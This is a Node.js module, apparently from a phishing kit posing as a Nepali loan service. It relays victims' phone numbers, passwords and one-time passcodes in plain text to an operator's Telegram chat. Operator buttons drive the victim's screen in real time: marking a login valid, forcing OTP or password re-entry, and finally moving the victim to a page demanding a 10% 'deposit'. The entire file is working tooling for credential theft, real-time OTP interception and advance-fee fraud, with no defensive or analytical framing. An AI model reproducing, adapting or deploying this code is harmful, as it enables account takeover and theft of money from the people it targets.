// telegram.js
require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const db = require('./db');

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const bot = new TelegramBot(BOT_TOKEN, {
  polling: true,
  request: {
    agentOptions: {
      family: 4,
      keepAlive: true
    }
  }
});

console.log('🤖 Telegram listener active...');

function formatNPR(num) {
  return Number(num || 0).toLocaleString('en-IN', { maximumFractionDigits: 0 });
}

async function sendApplicant(sessionId, phone, password) {
  const s = db.getSession(sessionId);

  const text =
`🇳🇵 *NEW NEPAL APPLICANT*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${phone}\`
🔑 Password: \`${password}\`
💰 Loan: \`NPR ${formatNPR(s.loanAmount)}\`
📈 Rate: \`${s.interestRate}% / year\`
📅 Months: \`${s.months}\`
💵 Monthly: \`NPR ${formatNPR(s.monthlyPayment)}\`
━━━━━━━━━━━━━━━
🆔 Session: \`${sessionId}\`
_⏱ Tap a button below_`;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Valid', callback_data: `valid_${sessionId}` },
      { text: '❌ Invalid', callback_data: `invalid_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    db.updateSession(sessionId, { messageId: msg.message_id });
  } catch (err) {
    console.error('❌ Telegram send error:', err.message);
  }
}

async function sendOTP(sessionId, phone, otp) {
  const s = db.getSession(sessionId);

  const text =
`🔐 *OTP SUBMITTED (NEPAL)*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${phone}\`
🔢 OTP: \`${otp}\`
💰 Loan: \`NPR ${formatNPR(s.loanAmount)}\`
🆔 Session: \`${sessionId}\``;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Complete', callback_data: `otp_complete_${sessionId}` },
      { text: '❌ Wrong', callback_data: `otp_wrong_${sessionId}` },
      { text: '🔑 Ask Password', callback_data: `otp_ask_pass_${sessionId}` }
    ]]
  };

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    db.updateSession(sessionId, { otpMessageId: msg.message_id });
  } catch (err) {
    console.error('❌ Telegram send error:', err.message);
  }
}

async function sendReenteredPassword(sessionId, phone, password) {
  const s = db.getSession(sessionId);

  const text =
`🔑 *PASSWORD RE-ENTERED*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${phone}\`
🔑 New Password: \`${password}\`
💰 Loan: \`NPR ${formatNPR(s.loanAmount)}\`
🆔 Session: \`${sessionId}\`
_⏳ Waiting for OTP from applicant..._`;

  try {
    const msg = await bot.sendMessage(CHAT_ID, text, { parse_mode: 'Markdown' });
    db.updateSession(sessionId, { passwordMessageId: msg.message_id });
  } catch (err) {
    console.error('❌ Telegram send error:', err.message);
  }
}

async function editMessage(messageId, text) {
  if (!messageId) return;
  try {
    await bot.editMessageText(text, {
      chat_id: CHAT_ID,
      message_id: messageId,
      parse_mode: 'Markdown'
    });
  } catch (err) {
    // ignore edit errors
  }
}

bot.on('callback_query', async (query) => {
  const data = query.data;
  const answer = (text) => bot.answerCallbackQuery(query.id, { text }).catch(() => {});

  // 1. VALID
  if (data.startsWith('valid_')) {
    const id = data.replace('valid_', '');
    const s = db.getSession(id);
    if (s) {
      db.updateSession(id, { stage: 'WAITING_OTP' });
      await editMessage(
        s.messageId,
`✅ *Validated — Waiting for OTP*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${s.phone}\`
🔑 Password: \`${s.password}\`
💰 Loan: \`NPR ${formatNPR(s.loanAmount)}\`
🆔 Session: \`${id}\`
_⏳ Applicant is entering OTP..._`
      );
    }
    await answer('✅ Marked Valid');
  }

  // 2. INVALID
  else if (data.startsWith('invalid_')) {
    const id = data.replace('invalid_', '');
    const s = db.getSession(id);
    if (s) {
      db.updateSession(id, { stage: 'INVALID' });
      await editMessage(
        s.messageId,
`❌ *Invalid Applicant*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${s.phone}\`
🔑 Password: \`${s.password}\`
🆔 Session: \`${id}\``
      );
    }
    await answer('❌ Marked Invalid');
  }

  // 3. OTP COMPLETE → Congratulations + Deposit
  else if (data.startsWith('otp_complete_')) {
    const id = data.replace('otp_complete_', '');
    const s = db.getSession(id);
    if (s) {
      const deposit = s.loanAmount * 0.1;
      db.updateSession(id, { stage: 'COMPLETED', otpStatus: 'COMPLETED' });
      await editMessage(
        s.otpMessageId,
`✅ *OTP COMPLETE — APPROVED*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${s.phone}\`
🔢 OTP: \`${s.otp}\`
💰 Loan: \`NPR ${formatNPR(s.loanAmount)}\`
💵 10% Deposit: \`NPR ${formatNPR(deposit)}\`
🆔 Session: \`${id}\`
🎉 Applicant is now on the deposit page.`
      );
    }
    await answer('✅ OTP Complete');
  }

  // 4. OTP WRONG → website resets OTP input
  else if (data.startsWith('otp_wrong_')) {
    const id = data.replace('otp_wrong_', '');
    const s = db.getSession(id);
    if (s) {
      db.updateSession(id, {
        stage: 'WAITING_OTP',
        otpStatus: 'WRONG',
        otp: null,
        otpAttempts: (s.otpAttempts || 0) + 1
      });
      await editMessage(
        s.otpMessageId,
`❌ *OTP WRONG — Re-entry Required*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${s.phone}\`
🆔 Session: \`${id}\`
_🔄 Applicant is entering a new OTP on the website..._`
      );
    }
    await answer('❌ OTP marked wrong — user will re-enter');
  }

  // 5. ASK PASSWORD → website switches to password re-entry screen
  else if (data.startsWith('otp_ask_pass_')) {
    const id = data.replace('otp_ask_pass_', '');
    const s = db.getSession(id);
    if (s) {
      db.updateSession(id, { stage: 'REENTER_PASSWORD', otpStatus: 'PENDING' });
      await editMessage(
        s.otpMessageId,
`🔑 *PASSWORD RE-ENTRY REQUESTED*
━━━━━━━━━━━━━━━
📱 Phone: \`+977${s.phone}\`
🔑 Current Password: \`${s.password}\`
🆔 Session: \`${id}\`
_🔄 Applicant is re-entering their password on the website..._`
      );
    }
    await answer('🔑 Asking password again on website');
  }
});

module.exports = { bot, sendApplicant, sendOTP, sendReenteredPassword };